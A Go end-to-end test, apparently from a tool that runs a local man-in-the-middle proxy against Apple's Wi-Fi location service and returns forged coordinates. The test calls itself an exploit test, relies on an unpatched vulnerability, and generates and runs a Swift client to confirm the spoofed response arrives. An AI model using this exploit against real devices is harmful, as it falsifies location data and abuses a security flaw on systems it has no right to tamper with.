//go:build darwin

package main

import (
	"bytes"
	"encoding/base64"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// Requires a vulnerable macOS/iOS version (CVE-2026-114015 not yet fixed) and
// network access to gs-loc.apple.com. Run with WLOC_E2E=1 go test -run E2E -v.
func TestMITMEndToEndWithURLSession(t *testing.T) {
	if os.Getenv("WLOC_E2E") == "" {
		t.Skip("set WLOC_E2E=1 to run the URLSession exploit test")
	}
	target := targetState{
		Enabled:            true,
		Latitude:           37.3349,
		Longitude:          -122.009,
		HorizontalAccuracy: 4,
		VerticalAccuracy:   10,
		Altitude:           480,
	}
	setTarget(target)
	if err := startMitm(19443); err != nil {
		t.Fatalf("startMitm: %v", err)
	}
	defer stopMitm()
	setLogLevel(levelDebug)
	probe, err := net.DialTimeout("tcp", "127.0.0.1:19443", 2*time.Second)
	if err != nil {
		t.Fatalf("local probe dial failed: %v", err)
	}
	probe.Close()

	reqBody := buildARPC(buildSampleRequestModel())
	want, err := buildSyntheticWLocResponse(reqBody, target)
	if err != nil {
		t.Fatalf("buildSyntheticWLocResponse: %v", err)
	}
	dir := t.TempDir()
	reqFile := filepath.Join(dir, "req.bin")
	if err := os.WriteFile(reqFile, reqBody, 0o644); err != nil {
		t.Fatal(err)
	}
	swiftSrc := `import Foundation
import Darwin
let args = CommandLine.arguments
let body = try! Data(contentsOf: URL(fileURLWithPath: args[1]))
let port = Int(args[2])!
let cfg = URLSessionConfiguration.ephemeral
cfg.connectionProxyDictionary = [
  kCFNetworkProxiesHTTPEnable as String: 1,
  kCFNetworkProxiesHTTPProxy as String: "127.0.0.1",
  kCFNetworkProxiesHTTPPort as String: port,
  kCFNetworkProxiesHTTPSEnable as String: 1,
  kCFNetworkProxiesHTTPSProxy as String: "127.0.0.1",
  kCFNetworkProxiesHTTPSPort as String: port,
]
let s = URLSession(configuration: cfg)
var req = URLRequest(url: URL(string: "https://gs-loc.apple.com/clls/wloc")!)
req.httpMethod = "POST"
req.httpBody = body
req.setValue("application/octet-stream", forHTTPHeaderField: "Content-Type")
let sem = DispatchSemaphore(value: 0)
s.dataTask(with: req) { data, resp, err in
  if let err = err {
    fputs("ERR \(err)\n", stderr)
    exit(2)
  }
  let http = resp as! HTTPURLResponse
  fputs("STATUS \(http.statusCode)\n", stderr)
  print((data ?? Data()).base64EncodedString())
  sem.signal()
}.resume()
sem.wait()
`
	swiftFile := filepath.Join(dir, "e2e.swift")
	if err := os.WriteFile(swiftFile, []byte(swiftSrc), 0o644); err != nil {
		t.Fatal(err)
	}
	out, err := exec.Command("swift", swiftFile, reqFile, "19443").CombinedOutput()
	if err != nil {
		t.Fatalf("swift e2e failed: %v\n%s", err, out)
	}
	lines := strings.Split(strings.TrimSpace(string(out)), "\n")
	b64 := strings.TrimSpace(lines[len(lines)-1])
	got, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		t.Fatalf("decode response: %v (out=%s)", err, out)
	}
	if !bytes.Equal(got, want) {
		t.Fatalf("response mismatch: got %d bytes want %d bytes\nout=%s", len(got), len(want), out)
	}
}
